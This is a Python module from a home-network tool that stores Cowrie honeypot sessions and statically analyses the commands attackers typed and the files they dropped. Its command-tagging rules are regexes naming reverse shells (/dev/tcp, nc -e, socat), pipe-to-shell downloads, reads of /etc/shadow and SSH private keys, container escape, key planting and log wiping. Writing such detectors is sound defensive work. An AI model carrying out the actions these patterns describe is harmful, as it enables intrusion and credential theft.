# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""
Honeypot session and malware analysis.

A Raspberry Pi running Cowrie (a medium-interaction SSH/Telnet honeypot) sends LanPulse each attacker session
(logins tried, every command typed) and every file the attacker downloaded or uploaded. This module stores them
and explains them: what the commands were trying to do, and what is inside each captured file.

SAFETY: analysis is STATIC ONLY. A captured file is read as bytes and inspected (hashes, file type, printable
strings, addresses and URLs inside it). It is never executed, never opened by an interpreter and never served back
to a browser as a file. The dashboard can show its contents as inert text or a hex listing (sample_content), which the
page inserts as plain text. It is stored under a hash-only file name in a private folder.
"""
from __future__ import annotations

import collections
import hashlib
import ipaddress
import json
import logging
import math
import os
import pathlib
import re
import sqlite3
import secrets
import struct
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

import archivelook
import scriptlook
import staticlook
import yaralook

log = logging.getLogger("lanpulse.honeyanalysis")

MAX_SAMPLE = 20 * 1024 * 1024         # largest file stored (bytes)
MAX_SAMPLES = 2000                     # files kept; the least recently seen are dropped first
MAX_STORE = 1024 * 1024 * 1024         # total bytes of stored files
MAX_LOGINS, MAX_CMDS, MAX_CMD_LEN, MAX_FILES = 200, 300, 8000, 20
MAX_CMD_TOTAL = 300_000                # characters of commands kept per session; later commands are cut to 200
VIEW_TEXT, VIEW_HEX = 256 * 1024, 16 * 1024    # bytes of a captured file shown per page
RETENTION_DAYS = 90
MAX_SESSIONS = 20000                   # sessions kept; the oldest are dropped first
MAX_SENSORS = 20
RATE = {"session": 60, "sample": 30}  # most the sensor may send per minute; a hijacked sensor can't flood LanPulse

# ------------------------------------------------------------------ small helpers
HEX64 = re.compile(r"^[0-9a-f]{64}$")

# Addresses and domains that show up in countless unrelated sessions (public resolvers, common sites). Sharing one of
# these says nothing about a common operator, so campaign correlation ignores them.
COMMON_INFRA = frozenset({
    "8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "9.9.9.9", "208.67.222.222", "208.67.220.220",
    "google.com", "github.com", "githubusercontent.com", "raw.githubusercontent.com", "example.com",
    "debian.org", "ubuntu.com", "microsoft.com", "cloudflare.com", "amazonaws.com", "pastebin.com",
    "ifconfig.me", "icanhazip.com", "ipify.org", "ipinfo.io", "ip-api.com", "ident.me", "checkip.dyndns.org",
    "ntp.org", "gitlab.com", "bitbucket.org", "sourceforge.net", "python.org", "pypi.org", "npmjs.com",
})


def _common_infra(value: str) -> bool:
    """True for a listed host or any subdomain of one (cdn.github.com, s3.amazonaws.com)."""
    v = value.lower().rstrip(".")
    return v in COMMON_INFRA or any(v.endswith("." + d) for d in COMMON_INFRA if "." in d and not d[0].isdigit())


# Tags nearly every bot shows; a shared mix of only these links unrelated sources, so it is not a behaviour pattern.
GENERIC_TAGS = frozenset({"recon", "recon-network", "download", "make-executable", "run-dropped-file",
                          "deletes-files", "kill-processes", "iot-botnet-probe"})
# A fingerprint this many unrelated sources share belongs to a common SSH library, not to one operator.
COMMON_CLIENT_SOURCES = 10


def _ssh_key_fingerprint(key_text) -> str:
    """OpenSSH-style SHA256 fingerprint of a public key line (base64 of the SHA-256 of the decoded key blob)."""
    import base64
    parts = str(key_text).split()
    try:
        blob = base64.b64decode(parts[1] + "=" * (-len(parts[1]) % 4), validate=True)
        return "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    except Exception:
        return "SHA256:" + hashlib.sha256(str(key_text).encode("utf-8", "replace")).hexdigest()[:32]


def defang(s: str) -> str:
    """Make a URL or address harmless to read and copy: hxxp://evil[.]com"""
    s = re.sub(r"^(\w+)://", lambda m: m.group(1).replace("t", "x", 2) + "://" if m.group(1).lower() in ("http", "https") else m.group(0), s)
    return s.replace(".", "[.]")


# Characters that could hide or reorder what an investigator reads: control codes, zero-width and direction marks.
_UNSAFE_TEXT = re.compile("[\x00-\x08\x0b-\x1f\x7f-\x9f​-‏ -‮⁦-⁩﻿]")


def inert_text(data: bytes) -> str:
    """A captured file as readable text. Nothing is interpreted; hidden and control characters become a visible mark."""
    return _UNSAFE_TEXT.sub("�", data.decode("utf-8", "replace").replace("\r\n", "\n"))


def hexdump(data: bytes, offset: int = 0) -> str:
    lines = []
    for i in range(0, len(data), 16):
        row = data[i:i + 16]
        hexes = " ".join(f"{b:02x}" for b in row)
        lines.append(f"{offset + i:08x}  {hexes:<47}  |{''.join(chr(b) if 32 <= b < 127 else '.' for b in row)}|")
    return "\n".join(lines)


def entropy(data: bytes) -> float:
    """Shannon entropy in bits per byte (0 to 8). Above about 7.2 usually means packed or encrypted."""
    if not data:
        return 0.0
    from collections import Counter
    n = len(data)
    return round(-sum(c / n * math.log2(c / n) for c in Counter(data).values()), 2)


def hashes(data: bytes) -> dict:
    return {"md5": hashlib.md5(data).hexdigest(), "sha1": hashlib.sha1(data).hexdigest(),
            "sha256": hashlib.sha256(data).hexdigest()}


def printable_strings(data: bytes, min_len: int = 6, limit: int = 400, max_total: int = 40000) -> list[str]:
    out, total = [], 0
    for m in re.finditer(rb"[\x20-\x7e]{%d,}" % min_len, data):
        s = m.group().decode("ascii")[:300]
        out.append(s)
        total += len(s)
        if len(out) >= limit or total >= max_total:
            break
    return out


MAX_PROGRAM_TEXT = 6_000_000    # characters of a program's text searched for family markers


def program_text(data: bytes) -> str:
    """Every readable string of a whole program, one per line, for the marker searches. printable_strings stops after the
    first 400, which in a real program are its library function names: a genuine 8 MB XMRig was never named because its
    own text starts at 5 MB. Kept to 4 characters and up (bot commands such as HOLD and JUNK are short), each string once."""
    out, total = {}, 0
    for m in re.finditer(rb"[\x20-\x7e]{4,}", data):
        s = m.group()[:4000]
        if s not in out:
            out[s] = None
            total += len(s) + 1
            if total >= MAX_PROGRAM_TEXT:
                break
    return b"\n".join(out).decode("ascii")


_ADDRESS_STRING = re.compile(r"(?:\w+(?:\+\w+)?://)?[A-Za-z0-9.-]{4,120}:\d{1,5}(?:/\S{0,200})?|"
                             r"(?:https?|ftp|tftp|stratum\+tcp|stratum\+ssl)://\S{4,200}", re.I)
_COMMAND_STRING = re.compile(r"\b(?:wget|curl|tftp|ftpget|nc|busybox)\b[^\n]{0,400}?(?:://|(?:\d{1,3}\.){3}\d)", re.I)


def address_strings(text: str, limit: int = 400) -> str:
    """The strings of a program that are an address with a port, a URL or a download command. Large programs are full of
    text that only looks like an address (version numbers, OIDs such as 2.5.29.15, package paths), so past the first
    strings only these count as indicators."""
    out = []
    for ln in text.split("\n"):
        if (":" in ln or "." in ln) and (_ADDRESS_STRING.fullmatch(ln) or _COMMAND_STRING.search(ln)):
            out.append(ln[:600])
            if len(out) >= limit:
                break
    return "\n".join(out)


# ------------------------------------------------------------------ file type
ELF_MACHINES = {2: "SPARC", 3: "x86", 4: "m68k", 8: "MIPS", 10: "MIPS (RS3000 little-endian)", 15: "PA-RISC",
                18: "SPARC32+", 20: "PowerPC", 21: "PowerPC64", 22: "S390", 40: "ARM", 42: "SuperH", 43: "SPARC64",
                50: "IA-64", 62: "x86-64", 92: "OpenRISC", 93: "ARCompact (Synopsys ARC 600/700)",
                94: "Xtensa", 183: "AArch64", 195: "ARCv2 (Synopsys ARC HS)", 243: "RISC-V", 258: "LoongArch"}


def identify(data: bytes) -> dict:
    """What kind of file this is, from its first bytes. Returns {kind, detail}."""
    head = data[:4096]
    if data[:4] == b"\x7fELF" and len(data) >= 64:
        try:
            bits = 64 if data[4] == 2 else 32
            end = "<" if data[5] == 1 else ">"
            machine = struct.unpack(end + "H", data[18:20])[0]
            if bits == 64:
                phoff, = struct.unpack(end + "Q", data[32:40])
                phentsize, phnum = struct.unpack(end + "HH", data[54:58])
                shnum, = struct.unpack(end + "H", data[60:62])
            else:
                phoff, = struct.unpack(end + "I", data[28:32])
                phentsize, phnum = struct.unpack(end + "HH", data[42:46])
                shnum, = struct.unpack(end + "H", data[48:50])
            dynamic = False
            loadable = False
            for i in range(min(phnum, 64)):
                o = phoff + i * phentsize
                if o + 4 > len(data):
                    continue
                p_type = struct.unpack(end + "I", data[o:o + 4])[0]
                if p_type == 3:                         # PT_INTERP
                    dynamic = True
                elif p_type == 1:                       # PT_LOAD
                    loadable = True
            arch = ELF_MACHINES.get(machine, f"machine {machine}")
            bits_txt = f"{bits}-bit {'little' if end == '<' else 'big'}-endian"
            link = "dynamically linked" if dynamic else "statically linked"
            extra = ", no section headers (stripped or packed)" if shnum == 0 else ""
            return {"kind": "elf", "detail": f"Linux ELF program, {arch}, {bits_txt}, {link}{extra}",
                    "arch": arch, "static": not dynamic, "loadable": loadable}
        except (struct.error, IndexError):
            return {"kind": "elf", "detail": "Linux ELF program (damaged header)", "arch": "", "static": False}
    if data[:2] == b"MZ":
        pe = struct.unpack("<I", data[0x3c:0x40])[0] if len(data) >= 0x40 else 0
        if pe and data[pe:pe + 4] == b"PE\x00\x00":
            return {"kind": "pe", "detail": "Windows program (PE)"}
        return {"kind": "pe", "detail": "DOS/Windows program (MZ)"}
    if data[:2] == b"\x1f\x8b":
        return {"kind": "archive", "detail": "gzip compressed data"}
    if data[:4] == b"PK\x03\x04":
        return {"kind": "archive", "detail": "ZIP archive"}
    if data[:3] == b"BZh":
        return {"kind": "archive", "detail": "bzip2 compressed data"}
    if data[:6] == b"\xfd7zXZ\x00":
        return {"kind": "archive", "detail": "xz compressed data"}
    if data[257:262] == b"ustar":
        return {"kind": "archive", "detail": "tar archive"}
    if data[:2] == b"#!":
        line = data[:120].split(b"\n", 1)[0].decode("latin-1", "replace")
        return {"kind": "script", "detail": f"script ({line.strip()[:60]})"}
    text = sum(1 for b in head if b in (9, 10, 13) or 32 <= b < 127)
    if head and text / len(head) > 0.92:
        low = head.decode("latin-1", "replace").lower()
        if re.search(r"<\?php|<html|<script", low):
            return {"kind": "web", "detail": "web page or PHP script"}
        if re.search(r"\b(import |def |print\()", low) and "python" in low or low.startswith("import "):
            return {"kind": "script", "detail": "Python script"}
        if re.search(r"\b(wget|curl|chmod|echo|cd |rm |export |for |if \[|busybox)\b", low):
            return {"kind": "script", "detail": "shell script"}
        return {"kind": "text", "detail": "text file"}
    return {"kind": "data", "detail": "unrecognized binary data"}


# ------------------------------------------------------------------ indicators inside text
RE_URL = re.compile(r"(?:https?|ftp|tftp|stratum\+tcp|stratum\+ssl)://[^\s'\"<>\\|;()`{}]{4,200}", re.I)
RE_IP = re.compile(r"(?<![\d.])(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)(?![\d.])")
RE_DOMAIN = re.compile(r"\b(?:[a-z0-9][a-z0-9-]{0,40}\.){1,8}(?:com|net|org|ru|cn|xyz|top|info|io|biz|cc|tk|pw|su|me|co|in|de|eu|uk|nl|fr|br|ir|kr|jp|online|site|club|icu|shop|live|today|pro|ws|to|"
                       r"store|cloud|tech|space|fun|host|cyou|sbs|buzz|lol|win|vip|zone|click|link|monster|rest|bond|lat)\b", re.I)
RE_EMAIL = re.compile(r"\b[a-z0-9._%+-]{2,40}@[a-z0-9.-]{3,60}\.[a-z]{2,10}\b", re.I)
RE_XMR = re.compile(r"\b4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}\b")
RE_BTC = re.compile(r"\b(?:bc1[a-z0-9]{25,60}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b")
RE_SSHKEY = re.compile(r"ssh-(?:rsa|ed25519|dss) AAAA[0-9A-Za-z+/=]{20,}(?: [\w@.\-]{1,40})?")


def _public_ip(s: str) -> bool:
    try:
        a = ipaddress.ip_address(s)
    except ValueError:
        return False
    return not (a.is_private or a.is_loopback or a.is_multicast or a.is_unspecified or a.is_reserved or a.is_link_local)


def _script_credentials(text: str, limit: int = 20) -> list[dict]:
    """Extract passwords explicitly embedded in automated SSH commands; not validated credentials."""
    out, seen = [], set()
    for line in text.splitlines():
        password = re.search(r"\bsshpass\s+-p\s*(['\"]?)([^\s'\";|]+)\1", line, re.I)
        if not password:
            continue
        target = re.search(r"\b([A-Za-z_][\w.-]{0,31})@(?:\$[A-Za-z_]\w*|[A-Za-z0-9.-]+)", line)
        item = {"service": "ssh", "username": target.group(1) if target else "", "password": password.group(2)}
        key = (item["service"], item["username"], item["password"])
        if key not in seen:
            seen.add(key)
            out.append(item)
        if len(out) >= limit:
            break
    return out


_B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"


def _btc_ok(addr: str) -> bool:
    """A Bitcoin address that passes its own check: bech32 (bc1...) by shape, legacy ones by their base58 checksum.
    A 32-character hex value such as an MD5 digest (3612f843...) can look like a legacy address but fails the check."""
    if addr.startswith("bc1"):
        return True
    n = 0
    for c in addr:
        n = n * 58 + _B58.index(c)
    raw = n.to_bytes(25, "big") if n.bit_length() <= 200 else b""
    return len(raw) == 25 and hashlib.sha256(hashlib.sha256(raw[:21]).digest()).digest()[:4] == raw[21:]


# XML namespace and schema hosts: an address inside xmlns="..." names a format, not a server the file talks to.
NAMESPACE_HOSTS = frozenset({"schemas.xmlsoap.org", "www.w3.org", "w3.org", "schemas.microsoft.com", "purl.org",
                             "xmlns.com", "ns.adobe.com", "schemas.openxmlformats.org", "schemas.android.com",
                             "www.apple.com", "java.sun.com", "xml.apache.org", "docs.oasis-open.org"})


def find_iocs(text: str, limit: int = 40) -> dict:
    """URLs, public IPs, domains, e-mails, wallets and SSH keys mentioned in a block of text."""
    def uniq(seq):
        seen, out = set(), []
        for x in seq:
            if x not in seen:
                seen.add(x)
                out.append(x)
        return out[:limit]

    urls = uniq(u for u in (m.group().rstrip(".,)") for m in RE_URL.finditer(text))
                if re.sub(r"^\w+(?:\+\w+)?://(?:[^@/]*@)?([^/:]+).*", r"\1", u).lower() not in NAMESPACE_HOSTS)
    url_hosts = {re.sub(r"^\w+(?:\+\w+)?://([^/:]+).*", r"\1", u) for u in urls} | NAMESPACE_HOSTS
    ips = uniq(m.group() for m in RE_IP.finditer(text) if _public_ip(m.group()))
    doms = uniq(m.group().lower() for m in RE_DOMAIN.finditer(text)
                if not re.fullmatch(r"[\d.]+", m.group()))
    return {
        "urls": [{"value": u, "defanged": defang(u)} for u in urls],
        "ips": [{"value": i, "defanged": defang(i)} for i in ips],
        "domains": [{"value": d, "defanged": defang(d)} for d in doms if d not in url_hosts][:limit],
        "emails": uniq(m.group() for m in RE_EMAIL.finditer(text)),
        "wallets": uniq([("Monero " + m.group()) for m in RE_XMR.finditer(text)] +
                        [("Bitcoin " + m.group()) for m in RE_BTC.finditer(text) if _btc_ok(m.group())]),
        "ssh_keys": uniq(m.group() for m in RE_SSHKEY.finditer(text)),
        "irc_servers": uniq(m.group().lower() for m in re.finditer(r"\b(?:[a-z0-9-]{1,63}\.){1,8}undernet\.org\b", text, re.I)),
        "irc_channels": uniq(m.group(1) for m in re.finditer(r"\bJOIN\s+(#[A-Za-z0-9_.-]+)", text, re.I)),
        "ports": uniq(int(m.group(1) or m.group(2)) for m in re.finditer(
            r"/dev/tcp/[^/\s]+/(\d{1,5})|\b(?:zmap|ssh|scp)\s+-p\s*(\d{1,5})", text, re.I)),
        "credentials": _script_credentials(text),
    }


# ------------------------------------------------------------------ what commands are trying to do
# (tag, label, MITRE ATT&CK technique, severity weight, pattern)
CMD_RULES = [
    ("download", "Downloads a file", "T1105", 25, r"\b(wget|curl|tftp|ftpget|ftp)\b(?!.*://(?:localhost|127\.|\[::1\]))(?!.*\s127\.\d+\.\d+\.\d+).*(://|\s\d+\.\d+\.\d+\.\d+)|\btftp\s+-"),
    ("pipe-to-shell", "Pipes a download straight into a shell", "T1059.004", 35, r"\b(curl|wget)\b[^|;]*\|\s*(sudo\s+)?(ba|da)?sh\b"),
    ("make-executable", "Makes a file executable", "T1222.002", 15, r"\bchmod\s+(?:-[A-Za-z]+\s+)*(?:[ugoa]*\+[rwst]*x|(?=[0-7]{3,4}\b)[0-7]*[1357][0-7]*)\b"),
    ("run-dropped-file", "Runs a file it just wrote", "T1059.004", 20, r"(?:^|[;&|({!]\s*|\b(?:sudo|nohup|exec|then|do|else|setsid)\s+)(?:\./[\w.\-]+|(?:/tmp|/var/tmp|/dev/shm|/var/run|/run)/[\w.\-]+|sh\s+[\w./][\w./\-]*\.sh|bash\s+[\w./][\w./\-]*)(?:\s|$|;)"),
    ("reverse-shell", "Opens a reverse shell", "T1059.004", 40, r"bash\s+-i\b[^;\n]*/dev/tcp/|\bnc(?:at)?\b[^;|\n]{0,300}?\s-e\b|bash\s+-i\s*>?&|\bmkfifo\b[^\n]*\b(?:nc|ncat|netcat|telnet|openssl|socat)\b|socket\.socket.*connect|"
     r"\bsocket\s*\([^)]*\)[^\n]{0,300}\bconnect\s*\([\s\S]{0,300}exec\s*\(?\s*[\"']/bin/(?:ba)?sh|"
     r"\bsocat\b(?=[^\n]{0,300}\btcp[46]?(?:-connect)?:)[^\n]{0,300}?\b(?:exec|system):['\"]?[\w/ .-]{0,40}?\b(?:ba)?sh\b|"
     r"\bfsockopen\s*\([\s\S]{0,300}(?:proc_open|shell_exec|exec|system|passthru|popen)\s*\(|"
     r"\bTCPSocket\.(?:open|new)\b[\s\S]{0,200}(?:exec|spawn|system)\b|"
     r"\b(?:nc|ncat|netcat|telnet)\s+[\w.:-]+\s+\d{1,5}\s*\|\s*(?:/bin/)?(?:ba)?sh\b"),
    ("persistence-cron", "Installs a scheduled task", "T1053.003", 25, r"\bcrontab\s+(?!-l\b)[-\w./~$\"']|/etc/cron|/var/spool/cron"),
    ("persistence-startup", "Adds itself to startup", "T1546", 25, r"(?:>>?|\btee\b|\bsed\s+-i|\bcp\b|\bmv\b|\bln\s+-s)[^\n]*(?:rc\.local|/etc/init\.d|\.bashrc|\.profile)|update-rc\.d|ld\.so\.preload"),
    ("ssh-key-plant", "Plants its own SSH key", "T1098.004", 50, r"(?:>>?|\btee\b|\bcp\b|\bmv\b|\binstall\b)[^\n]*authorized_keys|\bssh-copy-id\b"),
    ("ssh-key-copy", "Adds an SSH key from a local file", "T1098.004", 15, r"(?!)"),     # set by classify_command
    ("account-change", "Creates or changes accounts and passwords", "T1136.001", 25, r"\b(?:useradd|adduser|usermod|chpasswd)\b|(?:^|[;&|]\s*)(?:sudo\s+)?passwd\b(?!\s+-{1,2}h)"),
    ("recon", "Looks around the system", "T1082", 5, r"\b(uname|lscpu|nproc|hostname|whoami|lspci|lsb_release|free\s+-[mgh]|df\s+-h|uptime)\b|/proc/(cpuinfo|meminfo|version)|/etc/(passwd|issue|os-release|shadow)"),
    ("recon-network", "Looks at the network setup", "T1016", 5, r"\b(ifconfig|ip\s+(a|addr|route)|netstat|ss\s+-|arp\s+-a)\b|/proc/net"),
    ("process-discovery", "Lists running processes", "T1057", 10, r"(?:^|[;&|]\s*)(?:sudo\s+)?(?:ps\s+(?:aux|-ef|-e|ef)|pgrep\b|pidof\b|top\s+-b)"),
    ("account-discovery", "Enumerates local user accounts", "T1087.001", 10, r"(?:^|[;&|]\s*)(?:sudo\s+)?(?:getent\s+passwd|awk\s+[^\n]*/etc/passwd|grep\s+[^\n]*/etc/passwd|(?:cat|less|more)\s+/etc/passwd\b)"),
    ("credential-dump-shadow", "Reads the local shadow password database", "T1003.008", 30, r"(?:^|[;&|]\s*)(?:sudo\s+)?(?:cat|less|more|head|tail|grep|awk|sed)\s+[^\n]*/etc/shadow\b"),
    ("ssh-private-key-access", "Reads a local SSH private key", "T1552.004", 30, r"(?:^|[;&|]\s*)(?:sudo\s+)?(?:cat|less|more|head|tail|grep|awk|sed)\s+[^\n]*(?:/root/\.ssh/id_[^\s]*|/home/[^/\s]+/\.ssh/id_[^\s]*)"),
    ("credential-access", "Accesses local credential material (specific technique depends on artifact)", "Evidence-dependent", 0, r"(?:^|[;&|]\s*)(?:sudo\s+)?(?:cat|less|more|head|tail|grep|awk|sed)\s+[^\n]*(?:/etc/shadow|/root/\.ssh/id_[^\s]*|/home/[^/\s]+/\.ssh/id_[^\s]*)"),
    ("container-escape", "Attempts to access the host from a container", "T1611", 35, r"(?:^|[;&|]\s*)(?:sudo\s+)?nsenter\b|/proc/1/root|mount\s+[^\n]*\s/host(?:\s|$)|\bdocker\s[^\n;&|]*(?:-H\s*|-v\s*|--volume[=\s]|--host[=\s])(?:unix://)?/var/run/docker\.sock|(?:curl|wget)\s[^\n]*/var/run/docker\.sock|curl\s+[^\n]*--unix-socket\s+/var/run/docker\.sock|"
     r"\bdocker\s+run\b[^\n]*(?:-v\s*|--volume[=\s])/:/[\w/-]*[^\n]*\bchroot\b|\bdocker\s+run\b[^\n]*--privileged[^\n]*(?:-v\s*|--volume[=\s])/:/"),
    ("persistence-systemd", "Enables or installs a systemd service", "T1543.002", 25, r"(?:^|[;&|]\s*)(?:sudo\s+)?systemctl\s+enable\s+[^\s;]+|(?:tee|cp|mv|install)\s+[^\n]*/etc/systemd/system/[^\s;]+\.service|(?:echo|printf)\b[^\n]*>\s*/etc/systemd/system/[^\s;]+\.service"),
    ("miner", "Cryptocurrency mining", "T1496", 40, r"(?:^|[;&|]\s*|ExecStart=)(?:sudo\s+)?(?:nohup\s+)?(?:[\w$./{}~-]*/)?(?:xmrig|minerd|cpuminer(?:-multi)?)\b(?![./-])|stratum\+(?:tcp|ssl)://"),
    ("ssh-scan", "Scans for exposed SSH servers", "T1046", 30, r"\bzmap\b[^;\n]*-p\s*22|\bmasscan\b[^;\n]*\b22\b"),
    ("ssh-password-attack", "Automates SSH password attempts", "T1110.001", 35, r"\bsshpass\b"),
    ("miner-cleanup", "Removes competing miners or bot processes", "T1489", 15, r"\bkillall\b[^;\n]*(?:minerd|cpuminer|xmrig|kaiten)|\brm\s+-rf\b[^;\n]*(?:cpuminer|minerd|kaiten)"),
    ("kill-processes", "Kills other processes (often rival malware)", "T1489", 15, r"(?:^|[;&|({]\s*|\b(?:sudo|xargs|nohup|exec|then|do|else)\s+|/)(?:pkill|killall)\s+(?!-(?:HUP|USR[12]|0|s\s+(?:HUP|USR[12]))\b)|\bkill\s+-9\b|\bxargs\s+kill\b"),
    ("disable-defenses", "Turns off security tools", "T1562.001", 30, r"ufw\s+disable|setenforce\s+0|iptables\s+-F|service\s+\w*(firewall|apparmor|selinux)\w*\s+stop|systemctl\s+(stop|disable)\s+\w*(firewall|apparmor|auditd)|chattr\s+-i"),
    ("cover-tracks", "Erases its tracks", "T1070.003", 25, r"history\s+-c|unset\s+HISTFILE|HISTSIZE=0|HISTFILE=/dev/null|rm\s+-r?f?\s+[^;]*(?:/var/log/?(?:\*|\s|$|;)|/var/log/(?:wtmp|btmp|lastlog|auth\.log|secure|messages|syslog|audit)|\.bash_history)|(?<![>&\d])>\s*/var/log/(?:wtmp|btmp|lastlog|auth\.log|secure|messages|syslog)|(?:^|[;&|]\s*)(?:sudo\s+)?(?:/usr/bin/)?shred\s+[-\w/~.$]"),
    ("iot-botnet-probe", "Probes for a router or IoT shell (botnet style)", "T1059.004", 20,
     r"busybox\s+[A-Za-z]{3,10}\b|^(enable|system|shell|linuxshell|sh)$|/bin/busybox"),
    ("iot-exploit", "Carries exploits for routers or IoT devices", "T1190", 35, r"(?!)"),    # set by analyze_sample
    ("web-shell", "Runs commands sent to a web page (web shell)", "T1505.003", 50,
     r"\b(?:system|passthru|shell_exec|exec|popen|proc_open|pcntl_exec|eval|assert|create_function)\s*\(\s*(?:@?\s*(?:base64_decode|gzinflate|str_rot13|stripslashes|urldecode)\s*\(\s*)?@?\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES)\b"),
    ("vendor-install-script", "Runs a vendor's install script from its website", "T1059.004", 10, r"(?!)"),  # classify_command
    ("deletes-files", "Deletes files", "T1070.004", 10, r"\brm\s+-[a-z]*r[a-z]*f?\s+\S+|\brm\s+-f\s+\S+"),
]
_CMD_RULES = [(t, lab, att, w, re.compile(p, re.I | re.M)) for t, lab, att, w, p in CMD_RULES]
TAG_INFO = {t: {"label": lab, "attack": att, "weight": w} for t, lab, att, w, _ in CMD_RULES}
TAG_INFO["lanpulse-scan"] = {"label": "LanPulse's own scan", "attack": "", "weight": 0}


_MSG_START = re.compile(r"(?:^|[;&|({]|\b(?:then|do|else)\b)\s*(?:echo|printf)\b")
_PERSIST_TAGS = ("persistence-cron", "persistence-startup", "persistence-systemd")


def _strip_messages(cmd: str) -> str:
    """Blank the text of echo/printf commands that only print to the terminal. An installer that prints
    "run: curl https://... | bash" or "sudo ./wizard.sh --upgrade" as advice is not running it. The text stays when
    the output goes anywhere (> file, | crontab, | sh) or the text runs something itself ($(...) or backticks).
    One left-to-right pass per message, so the cost stays linear."""
    if "echo" not in cmd and "printf" not in cmd:
        return cmd
    out, pos = [], 0
    for m in _MSG_START.finditer(cmd):
        if m.start() < pos:
            continue
        i, quote, n = m.end(), "", len(cmd)
        while i < n:
            c = cmd[i]
            if quote:
                if c == "\\" and quote == '"':
                    i += 2
                    continue
                if c == quote:
                    quote = ""
            elif c in "'\"":
                quote = c
            elif c == "\\":
                i += 2
                continue
            elif c in ";&|<>)}\n":
                break
            i += 1
        end = min(i, n)
        span = cmd[m.end():end]
        # Anything later on the line that redirects or pipes may take this output, as in (crontab -l; echo '...') | crontab -
        goes_somewhere = re.search(r"[<>]|(?<!\|)\|(?!\|)", cmd[end:]) is not None
        if goes_somewhere or "$(" in span or "`" in span:
            continue
        out.append(cmd[pos:m.end()])
        out.append(' ""')
        pos = end
    out.append(cmd[pos:])
    return "".join(out)


# Where a planted key comes from decides how suspicious it is. A key written out literally, fetched from the internet,
# taken from a temporary folder or echoed from a variable is how intruders keep a way back in. Copying an admin's own
# public key file (from /boot on a Raspberry Pi, from ~/.ssh/*.pub, by ssh-copy-id to another host) is provisioning.
_KEY_FROM_LOCAL_FILE = re.compile(
    r"^\s*(?:sudo\s+)?(?:cat|cp|install)(?:\s+-\w+(?:\s+\d+)?)*\s+\"?(?!/tmp/|/var/tmp/|/dev/shm/|\$)"
    r"[\w./~{}-]+\"?\s+(?:>>?\s*)?[\w./~${}\"-]*authorized_keys\"?\s*$", re.I)
_SSH_COPY_ID = re.compile(r"\bssh-copy-id\b[^\n;&|]*", re.I)

# Official install scripts that projects tell people to pipe into a shell. Only HTTPS, and only the project's own host:
# raw GitHub, paste sites and bare addresses are what droppers use, so they stay "pipes a download into a shell".
VENDOR_INSTALL_HOSTS = frozenset({
    "get.docker.com", "test.docker.com", "packages.gitlab.com", "deb.nodesource.com", "rpm.nodesource.com", "sh.rustup.rs",
    "get.k3s.io", "tailscale.com", "pkgs.tailscale.com", "install.pi-hole.net", "get.helm.sh", "install.python-poetry.org",
    "astral.sh", "deno.land", "bun.sh", "get.sdkman.io", "install.crowdsec.net", "my-netdata.io", "get.netdata.cloud",
    "packagecloud.io", "get.casaos.io", "downloads.nordcdn.com", "repo.anaconda.com", "pkg.cloudflare.com",
    "fnm.vercel.app", "get.pnpm.io", "cli.github.com", "starship.rs", "brew.sh", "get.acme.sh",
})
_PIPE_URL = re.compile(r"\b(?:curl|wget)\b[^|;\n]*?(\w+)://([^/\s'\"]+)[^|;\n]*\|\s*(?:sudo\s+(?:-\w+\s+)*)?(?:env\s+[^|;\n]*)?(?:ba|da|z)?sh\b")


def _vendor_pipe(cmd: str) -> bool:
    pipes = _PIPE_URL.findall(cmd)
    return bool(pipes) and all(scheme.lower() == "https" and host.lower().split(":")[0] in VENDOR_INSTALL_HOSTS
                               for scheme, host in pipes)


def classify_command(cmd: str) -> list[str]:
    cmd = _strip_messages(cmd.strip())
    tags = [t for t, _, _, _, rx in _CMD_RULES if rx.search(cmd)]
    if "ssh-key-plant" in tags and not RE_SSHKEY.search(cmd) and (
            _KEY_FROM_LOCAL_FILE.search(cmd) or (_SSH_COPY_ID.search(cmd) and "authorized_keys" not in cmd)):
        tags = ["ssh-key-copy" if t == "ssh-key-plant" else t for t in tags]
    if "pipe-to-shell" in tags and _vendor_pipe(cmd):
        tags = ["vendor-install-script" if t == "pipe-to-shell" else t for t in tags if t != "download"]
    if "account-change" in tags and re.fullmatch(
            r"\s*(?:sudo\s+)?(?:useradd|adduser)(?=[^\n;&|]*\s(?:--system\b|-[a-zA-Z]*r))"
            r"(?=[^\n;&|]*\s(?:-[a-zA-Z]*s|--shell[= ]?)\s*(?:/usr)?/s?bin/(?:false|nologin)\b)[^\n;&|]*", cmd):
        tags.remove("account-change")                       # a no-login system account for a service
    if "make-executable" in tags and re.fullmatch(r"\s*(?:sudo\s+)?chmod\s+(?:-R\s+)?[0-7]?7[0-5]{2}\s+[\w./~${}\"-]*\.ssh/?\"?\s*", cmd):
        tags.remove("make-executable")                      # chmod 700 ~/.ssh: a folder's permission, not a program
    tags = list(dict.fromkeys(tags))
    if re.match(r"(?:sudo\s+)?rm\s+-", cmd) and not re.search(r"[;&|`]|\$\(", cmd):
        # One rm naming /etc/cron.d/x or a .service file removes a scheduled task; it does not install one.
        tags = [t for t in tags if t not in _PERSIST_TAGS]
    return tags


def analyze_commands(cmds: list[str]) -> dict:
    """Tag each typed command, then summarise the session."""
    rows, tags, urls = [], {}, []
    for c in cmds[:MAX_CMDS]:
        c = str(c)[:MAX_CMD_LEN]
        t = classify_command(c)
        rows.append({"cmd": c, "tags": t})
        for x in t:
            tags[x] = tags.get(x, 0) + 1
    joined = "\n".join(r["cmd"] for r in rows)
    iocs = find_iocs(joined)
    score = min(100, sum(TAG_INFO[t]["weight"] for t in tags))
    return {"commands": rows, "tags": sorted(tags, key=lambda t: -TAG_INFO[t]["weight"]), "iocs": iocs, "score": score}

# Campaigns and C2 both need the same per-session evidence (behavior tags and indicators pulled from the
# typed commands). Running ~30 regexes over every command of 20,000 sessions took close to a minute, so the
# result is kept per session in the session_intel table and reused until the commands or these rules change.
